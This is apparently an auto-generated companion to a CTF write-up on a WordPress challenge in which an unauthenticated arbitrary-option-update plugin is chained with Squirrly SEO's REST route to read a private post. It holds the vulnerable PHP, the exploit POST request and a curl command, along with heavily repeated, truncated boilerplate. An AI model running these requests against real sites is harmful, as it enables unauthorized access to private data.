# Up To You

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-668586EC70240016`
> Repository: siunam321/CTF-Writeups
> Original path: Patchstack-Alliance-CTF-S02E01/Up-To-You/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Patchstack-Alliance-CTF-S02E01/Up-To-You/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `idor`
**Platform:** Patchstack Alliance CTF S 02 E 01
**Difficulty:** 

## Description

3 solves / 980 points Overall difficulty for me (From 1-10 stars): ★★★★☆☆☆☆☆☆

## Concept

3 solves / 980 points Overall difficulty for me (From 1-10 stars): ★★★★☆☆☆☆☆☆

## Objective

Reproduce the documented solution for Up To You and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Enumeration
- Enumeration (command 2)
- Enumeration (command 3)
- Exploitation

## Tools

curl, file, docker

## Phases

### enumeration: Enumeration

In this challenge, we can download a file: Just like my writeup for the other challenges, we should first take a look at the docker/wordpress/toolbox/Makefile file: In here, the WordPress site is installed with plugins called test-plugin, squirrly-seo, and slim-seo. It also created a private post with the flag in its content. Now, let's setup our own WordPress site and install those plugins! In plugin test-plugin, it has this simple unauthenticated AJAX action called uptoyou with callback functi

```bash
┌[siunam♥Mercury]-(~/ctf/Patchstack-Alliance-CTF-S02E01/Up-To-You)-[2025.02.24|23:27:02(HKT)]
└> file attachment.zip
attachment.zip: Zip archive data, at least v1.0 to extract, compression method=store
┌[siunam♥Mercury]-(~/ctf/Patchstack-Alliance-CTF-S02E01/Up-To-You)-[2025.02.24|23:27:03(HKT)]
└> unzip attachment.zip
Archive:  attachment.zip
   creating: server-given/
  inflating: server-given/deploy.sh
  inflating: server-given/Makefile
  inflating: server-given/.DS_Store
   creating: server-given/docker/
   creating: server-given/docker/wordpress/
   creating: server-given/docker/wordpress/toolbox/
  inflating: server-given/docker/wordpress/toolbox/Makefile
   creating: server-given/docker/wordpress/toolbox/plugins/
   creating: server-given/docker/wordpress/toolbox/plugins/test-plugin/
  inflating: server-given/docker/wordpress/toolbox/plugins/test-plugin/test-plugin.php
  inflating: server-given/docker/wordpress/toolbox/Dockerfile
 extracting: server-given/Dockerfile
  inflating: server-given/.env
  inflating: server-given/docker-compose.yml
```

**Expected:** [...]
$(WP_CLI) plugin activate test-plugin
$(WP_CLI) plugin install squirrly-seo --activate
$(WP_CLI) plugin install slim-seo --activate
$(WP_CLI) post create --post_type='post' --post_title='uptoyou' --post_content='$(FLAG_FLAG)' --post_status='private'
...
function update_option( $option, $value, $autoload = null ) {
    [...]
    if ( is_scalar( $option ) ) {
        $option = trim( $option );
    }
    [...]
}
...
function uptoyou(){
    [...]
    update_option($option_name, wp_json_encode($_POST["option_value"]));
    [...]
}
...
root@696f4ad945a6:/# mysql -umydbuser -pmydbpassword -Dmydbname
[...]
mysql> SELECT * FROM wp_options WHERE option_value LIKE '{"%';
[...]
+-----------+-------------+---------------------------------------------------------------+----------+
| option_id | option_name | option_value                                                  | autoload |
+-----------+-------------+---------------------------------------------------------------+----------+
|       161 | sq_options  | {"sq_version":"12.4.04","sq_api":"",[...],"sq_message":false} | auto     |
+-----------+-------------+---------------------------------------------------------------+----------+
...

### enumeration: Enumeration (command 2)

In this challenge, we can download a file: Just like my writeup for the other challenges, we should first take a look at the docker/wordpress/toolbox/Makefile file: In here, the WordPress site is installed with plugins called test-plugin, squirrly-seo, and slim-seo. It also created a private post with the flag in its content. Now, let's setup our own WordPress site and install those plugins! In plugin test-plugin, it has this simple unauthenticated AJAX action called uptoyou with callback functi

```php
add_action("wp_ajax_nopriv_uptoyou", "uptoyou");

function uptoyou(){
    $option_name = $_POST["option_name"];
    $nope = array('users_can_register', 'auto_update_core_minor', 'auto_update_core_dev', 'upload_url_path', 'mailserver_pass', 'wp_user_roles', 'template', 'blog_public', 'html_type', 'sticky_posts', 'use_balanceTags', 'page_for_posts', 'permanent-links', 'hack_file', 'multisite', 'comment_max_links', 'mailserver_login', 'use_trackback', 'comments_per_page', 'default_pingback_flag', 'siteurl', 'enable_app', 'large_size_w', 'default_comments_page', 'default_comment_status', 'links', 'moderation_keys', 'sidebars_widgets', 'posts_per_page', 'links_updated_date_format', 'default_role', 'theme', 'advanced_edit', 'image_default_link_type', 'blogname', 'thumbnail_size_w', 'admin_email', 'enable_xmlrpc', 'rss_use_excerpt', 'require_name_email', 'comment_whitelist', 'medium_large_size_h', 'show_comments_cookies_opt_in', 'comment_order', 'use_balancetags', 'close_comments_for_old_posts', 'gzipcompression', 'use_smilies', 'upload_path', 'moderation_notify', 'close_comments_days_old', 'medium_size_w', 'show_on_front', 'reading', 'show_avatars', 'default_post_format', 'site_icon', 'comments_notify', 'adminhash', 'gmt_offset', 'rewrite_rules', 'rss_language', 'thread_comments_depth', 'permalink_structure', 'default_category', 'links_recently_updated_append', 'thread_comments', 'home', 'widget_categories', 'use_linksupdate', 'default_post_edit_rows', 'comment_moderation', 'start_of_week', 'wp_page_for_privacy_policy', 'date_format', 'widget_text', 'active_plugins', 'avatar_default', 'timezone_string', 'auto_update_core_major', 'default_ping_status', 'tag_base', 'media', 'widget_rss', 'general', 'time_format', 'large_size_h', 'others', 'embed_size_w', 'posts_per_rss', 'image_default_size', 'mailserver_url', 'fileupload_maxk', 'page_comments', 'links_recently_updated_time', 'thumbnail_size_h', 'page_on_front', 'uploads_use_yearmonth_folders', 'ping_sites', 'comment_registration', 'thumbnail_crop', 'medium_large_size_w', 'recently_edited', 'image_default_align', 'avatar_rating', 'links_recently_updated_prepend', 'new_admin_email', 'comments', 'embed_size_h', 'default_email_category', 'embed_autourls', 'stylesheet', 'blacklist_keys', 'https_detection_errors', 'medium_size_h', 'category_base', 'blogdescription', 'avatars', 'mailserver_port', 'default_link_category', 'secret', 'writing', 'blog_charset');

    if(!in_array($option_name, $nope)){
        update_option($option_name, wp_json_encode($_POST["option_value"]));
    }

    echo "option updated";
}
```

**Expected:** [...]
$(WP_CLI) plugin activate test-plugin
$(WP_CLI) plugin install squirrly-seo --activate
$(WP_CLI) plugin install slim-seo --activate
$(WP_CLI) post create --post_type='post' --post_title='uptoyou' --post_content='$(FLAG_FLAG)' --post_status='private'
...
function update_option( $option, $value, $autoload = null ) {
    [...]
    if ( is_scalar( $option ) ) {
        $option = trim( $option );
    }
    [...]
}
...
function uptoyou(){
    [...]
    update_option($option_name, wp_json_encode($_POST["option_value"]));
    [...]
}
...
root@696f4ad945a6:/# mysql -umydbuser -pmydbpassword -Dmydbname
[...]
mysql> SELECT * FROM wp_options WHERE option_value LIKE '{"%';
[...]
+-----------+-------------+---------------------------------------------------------------+----------+
| option_id | option_name | option_value                                                  | autoload |
+-----------+-------------+---------------------------------------------------------------+----------+
|       161 | sq_options  | {"sq_version":"12.4.04","sq_api":"",[...],"sq_message":false} | auto     |
+-----------+-------------+---------------------------------------------------------------+----------+
...

### enumeration: Enumeration (command 3)

In this challenge, we can download a file: Just like my writeup for the other challenges, we should first take a look at the docker/wordpress/toolbox/Makefile file: In here, the WordPress site is installed with plugins called test-plugin, squirrly-seo, and slim-seo. It also created a private post with the flag in its content. Now, let's setup our own WordPress site and install those plugins! In plugin test-plugin, it has this simple unauthenticated AJAX action called uptoyou with callback functi

```bash
┌[siunam♥Mercury]-(~/ctf/Patchstack-Alliance-CTF-S02E01/Up-To-You)-[2025.02.25|10:53:08(HKT)]
└> docker container ls
CONTAINER ID   IMAGE                               COMMAND                  CREATED          STATUS          PORTS                   [...]
696f4ad945a6   mysql:8.0.20                        "docker-entrypoint.s…"   15 minutes ago   Up 15 minutes   0.0.0.0:3306->3306/tcp, [::]:3306->3306/tcp, 33060/tcp                                     mysql-wpd
┌[siunam♥Mercury]-(~/ctf/Patchstack-Alliance-CTF-S02E01/Up-To-You)-[2025.02.25|10:53:12(HKT)]
└> docker exec -it 696f4ad945a6 /bin/bash
root@696f4ad945a6:/#
```

**Expected:** [...]
$(WP_CLI) plugin activate test-plugin
$(WP_CLI) plugin install squirrly-seo --activate
$(WP_CLI) plugin install slim-seo --activate
$(WP_CLI) post create --post_type='post' --post_title='uptoyou' --post_content='$(FLAG_FLAG)' --post_status='private'
...
function update_option( $option, $value, $autoload = null ) {
    [...]
    if ( is_scalar( $option ) ) {
        $option = trim( $option );
    }
    [...]
}
...
function uptoyou(){
    [...]
    update_option($option_name, wp_json_encode($_POST["option_value"]));
    [...]
}
...
root@696f4ad945a6:/# mysql -umydbuser -pmydbpassword -Dmydbname
[...]
mysql> SELECT * FROM wp_options WHERE option_value LIKE '{"%';
[...]
+-----------+-------------+---------------------------------------------------------------+----------+
| option_id | option_name | option_value                                                  | autoload |
+-----------+-------------+---------------------------------------------------------------+----------+
|       161 | sq_options  | {"sq_version":"12.4.04","sq_api":"",[...],"sq_message":false} | auto     |
+-----------+-------------+---------------------------------------------------------------+----------+
...

### exploitation: Exploitation

Armed with above information, we can get the flag via the following requests: First, update option sq_options's JSON attribute sq_api and sq_cloud_connect to be an non-fasly value, and update sq_cloud_token to any string via arbitrary option update in test-plugin's AJAX action uptoyou: Then, we can get the private flag post via REST route /squirrly/get/. Note that the token parameter's value must match to the updated one. In my case, the API token is string token: <REDACTED_SECRET> <REDACTED_FLAG>

Documented artifact:
POST / HTTP/1.1
Host: {target_ip}:9177
Content-Type: application/x-www-form-urlencoded
Content-Length: 135

action=uptoyou&option_name=sq_options&option_value[sq_api]=anything&option_value[sq_cloud_connect]=1&option_value[sq_cloud_token]=token

### exploitation: Exploitation (command 2)

Armed with above information, we can get the flag via the following requests: First, update option sq_options's JSON attribute sq_api and sq_cloud_connect to be an non-fasly value, and update sq_cloud_token to any string via arbitrary option update in test-plugin's AJAX action uptoyou: Then, we can get the private flag post via REST route /squirrly/get/. Note that the token parameter's value must match to the updated one. In my case, the API token is string token: <REDACTED_SECRET> <REDACTED_FLAG>

```bash
┌[siunam♥Mercury]-(~/ctf/Patchstack-Alliance-CTF-S02E01/Up-To-You/server-given/docker/wordpress/toolbox/plugins)-[2025.02.26|20:52:14(HKT)]
└> curl -s --get http://{target_ip}:9177/ --data 'rest_route=/squirrly/get/&token=<REDACTED_SECRET>' | jq -r '.["post_content"]' | tr -d '"'
<REDACTED_FLAG>
```

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `Patchstack-Alliance-CTF-S02E01/Up-To-You/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Patchstack-Alliance-CTF-S02E01/Up-To-You/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
